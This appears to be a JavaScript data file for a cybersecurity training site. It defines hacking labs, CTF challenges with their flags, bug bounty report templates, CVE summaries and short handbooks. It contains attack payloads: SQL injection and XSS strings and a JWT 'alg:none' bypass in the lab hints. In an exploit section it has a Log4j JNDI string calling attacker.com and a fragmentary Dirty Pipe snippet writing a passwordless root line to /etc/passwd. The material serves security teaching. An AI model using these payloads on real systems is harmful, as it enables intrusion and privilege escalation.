      "Craft a payload that forces the SQL query to evaluate to true",
      "Bypass the login screen and fetch the flag"
    ],
    hints: [
      "Try inputting: admin' OR '1'='1 in the username field.",
      "The password field can be anything if the SQL logic bypasses verification."
    ],
    flagHash: "SECUREAXIS{SQLI_LOG1N_BYPASS_99}"
  },
  {
    id: "xss-cookie-steal",
    title: "Stored XSS Lab",
    description: "Exploit a comments box vulnerable to Stored Cross-Site Scripting (XSS) to execute arbitrary JavaScript.",
    difficulty: "Intermediate",
    xpReward: 200,
    type: "xss",
    objectives: [
      "Inject a payload that triggers an alert box",
      "Submit the payload to the comment system",
      "Read the administrative session cookie flag"
    ],
    hints: [
      "Try using a classic image onerror payload: <img src=x onerror=alert(1)>",
      "Once executed, inspect the alert popup or page state to find the flag."
    ],
    flagHash: "SECUREAXIS{ST0R3D_XSS_FL4G_12}"
  },
  {
    id: "nmap-port-scanning",
    title: "Nmap Reconnaissance Lab",
    description: "Scan a simulated IP host using built-in interactive scanning commands to locate the active SSH/Web ports.",
    difficulty: "Beginner",
    xpReward: 120,
    type: "nmap",
    objectives: [
      "Verify target IP online status",
      "Scan the target ports using Nmap",
      "Find the open high port flag"
    ],
    hints: ["Try executing: nmap -sS 10.10.10.15", "Look for services running on non-standard ports."],
    flagHash: "SECUREAXIS{NMAP_SC4N_D0NE_90}"
  },
  {
    id: "jwt-token-abuse",
    title: "JWT Signature Bypass Lab",
    description: "Manipulate a JSON Web Token payload, modify user roles, and access admin portals.",
    difficulty: "Advanced",
    xpReward: 250,
    type: "jwt",
    objectives: [
      "Decode the current authorization JWT cookie",
      "Modify the role claims field to admin",
      "Subvert the signature verification"
    ],
    hints: ["Try changing the algorithm header 'alg' to 'none' and clearing the signature part.", "Encode the new JSON header and payload in Base64."],
    flagHash: "SECUREAXIS{JWT_N0N3_ALGW_77}"
  }
];

const CTF_DATA = {
  challenges: [
    { id: "ctf-1", title: "Super Cipher", category: "Cryptography", difficulty: "Beginner", points: 50, description: "We intercepted this cipher text: 'VGEHERNKVF_PGS_SEVRAG_01'. It seems to be encoded with a Caesar Cipher of shift 13 (ROT13). Decode it to find the flag in the format SECUREAXIS{...}.", flag: "SECUREAXIS{GRS_01}" },
    { id: "ctf-2", title: "Agent Web Inspector", category: "Web Security", difficulty: "Beginner", points: 75, description: "A secure console exists on a remote host. The developer says the key is commented out in the HTML structure. Look at the webpage source to locate it.", flag: "SECUREAXIS{INSP3CT_S0URC3_22}" },
    { id: "ctf-3", title: "B64 Stack", category: "Reverse Engineering", difficulty: "Intermediate", points: 150, description: "A simple binary checks input. The binary decodes 'U0VDVVJFQVhJU3tCVDJfTDRCXzMzfQ==' using Base64 and compares it. What is the value?", flag: "SECUREAXIS{BT2_L4B_33}" }
  ]
};

const BUG_BOUNTY_DATA = {
  templates: [
    {
      title: "Subdomain Takeover Report",
      content: `### Summary\nA subdomain takeover vulnerability was identified on **[SUBDOMAIN.EXAMPLE.COM]**. The subdomain points to a cloud service provider (e.g., AWS S3, GitHub Pages) but has no active deployment, allowing an attacker to claim it and host arbitrary content.\n\n### Steps to Reproduce\n1. Query DNS records: \`dig subdomain.example.com\`\n2. Notice the CNAME points to \`unclaimed-bucket.s3.amazonaws.com\`\n3. Visit the subdomain showing a 'NoSuchBucket' error.\n4. Register the bucket on AWS to gain control of the host.\n\n### Impact\nAttackers can host phishing pages, execute scripts under the victim domain context, and hijack session cookies.`
    },
    {
      title: "Reflected XSS on Search Parameter",
      content: `### Summary\nReflected Cross-Site Scripting (XSS) was found on the search query parameter. User input is reflected without sanitization, permitting execution of malicious JavaScript.\n\n### Vulnerable URL\n\`https://example.com/search?q=test\`\n\n### Steps to Reproduce\n1. Visit URL: \`https://example.com/search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E\`\n2. Observe the alert dialog showing the domain name.\n\n### Impact\nCookie theft, credential hijacking, and defacement.`
    }
  ],
  programs: [
    { name: "SecureAxis Corp Bug Bounty", bountyMax: "$5,000", domains: ["*.secureaxis.com"], inScope: ["Web Application (OWASP)", "REST API Endpoints", "OAuth Gateways"], outScope: ["DDoS/DoS attacks", "Social Engineering / Phishing", "Spamming"] },
    { name: "MegaBank International", bountyMax: "$15,000", domains: ["api.megabank.com", "portal.megabank.com"], inScope: ["Financial transaction logic", "SQL Injection", "IDOR / BOLA"], outScope: ["Static file hosting", "Internal dev sites"] }
  ]
};

const CAREER_DATA = {
  questions: [
    { q: "What is the difference between asymmetric and symmetric encryption?", a: "Symmetric encryption uses the same key for encryption and decryption. Asymmetric encryption uses a public key to encrypt and a private key to decrypt." },
    { q: "Explain the Handshake process of TCP.", a: "TCP uses a three-way handshake: SYN (Synchronize), SYN-ACK (Synchronize-Acknowledge), and ACK (Acknowledge) to establish a connection." },
    { q: "What is Cross-Site Request Forgery (CSRF)?", a: "CSRF forces a logged-in user to execute unwanted actions on a web application where they are currently authenticated, typically via malicious links or hidden forms." }
  ]
};

const VM_TEMPLATES_DATA = [
  { id: "kali", name: "Kali Linux", type: "Security OS", desc: "Industry standard Debian-based Linux distribution containing advanced penetration testing tools." },
  { id: "parrot", name: "Parrot OS", type: "Security OS", desc: "Lightweight, security-focused GNU/Linux distribution optimized for cloud penetration testing and privacy." },
  { id: "ubuntu", name: "Ubuntu 22.04 LTS", type: "Server OS", desc: "Clean Linux server container setup for sysadmin and networking diagnostics practice." },
  { id: "metasploitable", name: "Metasploitable 2", type: "Vulnerable Linux VM", desc: "Vulnerable Ubuntu Linux image preconfigured with multiple weak services (FTP, SSH, Apache, Samba)." },
  { id: "dvwa", name: "Damn Vulnerable Web App (DVWA)", type: "Vulnerable Web", desc: "PHP/MySQL web application designed to test skills across SQLi, XSS, CSRF, and command execution." },
  { id: "juiceshop", name: "OWASP Juice Shop", type: "Vulnerable Web", desc: "Modern Node.js/Angular/Express application with multiple vulnerabilities across client-side logic and database structures." }
];

const CVE_EXPLOIT_DB = {
  cves: [
    { id: "CVE-2021-44228", title: "Log4Shell (Apache Log4j)", score: "10.0 Critical", desc: "Remote code execution vulnerability in Apache Log4j 2.x. Untrusted input parsed in logger statements triggers LDAP Lookups executing arbitrary Java binaries." },
    { id: "CVE-2022-0847", title: "Dirty Pipe (Linux Kernel)", score: "7.8 High", desc: "Privilege escalation vulnerability in the Linux kernel allowing writing data to read-only files, resulting in local root access." },
    { id: "CVE-2023-38831", title: "WinRAR RCE", score: "7.8 High", desc: "Allows attackers to execute arbitrary code when a victim opens a crafted ZIP file containing special directory linkages." }
  ],
  exploits: [
    { title: "Log4j RCE LDAP Exploit Generator", language: "Python", type: "Web Exploitation", code: "import requests\ntarget = input('Target URL: ')\npayload = '${jndi:ldap://attacker.com/a}'\nrequests.post(target, data={'username': payload})" },
    { title: "Dirty Pipe local privilege escalation exploit", language: "C", type: "Local Privilege Escalation", code: "// Open target read-only file\nint fd = open(\"/etc/passwd\", O_RDONLY);\n// Pipe allocation and splicing code\nwrite(pipefd[1], \"root::0:0:root:/root:/bin/bash\", 30);" }
  ]
};

const RESOURCES_HANDBOOKS = {
  "linux-handbook": {
    title: "Linux Command Line Cheat Sheet & Handbook",
    sections: [
      { name: "Navigation", content: "ls -la (list files detailed/hidden)\ncd <dir> (change directory)\npwd (print working directory)" },
      { name: "File Operations", content: "cat <file> (print file)\nnano <file> (terminal text editor)\nrm -rf <path> (force delete file/directory)" },
      { name: "Permissions", content: "chmod +x <file> (make executable)\nchown root:root <file> (change ownership)" }
    ]
  },
  "web-handbook": {
    title: "OWASP Web Vulnerabilities Handbook",
    sections: [
      { name: "SQL Injection", content: "Occurs when data is injected into SQL queries. Defense: Prepared statements." },
      { name: "Cross-Site Scripting (XSS)", content: "Injecting scripts executed in browser context. Defense: Contextual output encoding." },
      { name: "IDOR", content: "Direct object reference without auth check. Defense: Server-side ownership checks." }
    ]
  }
};
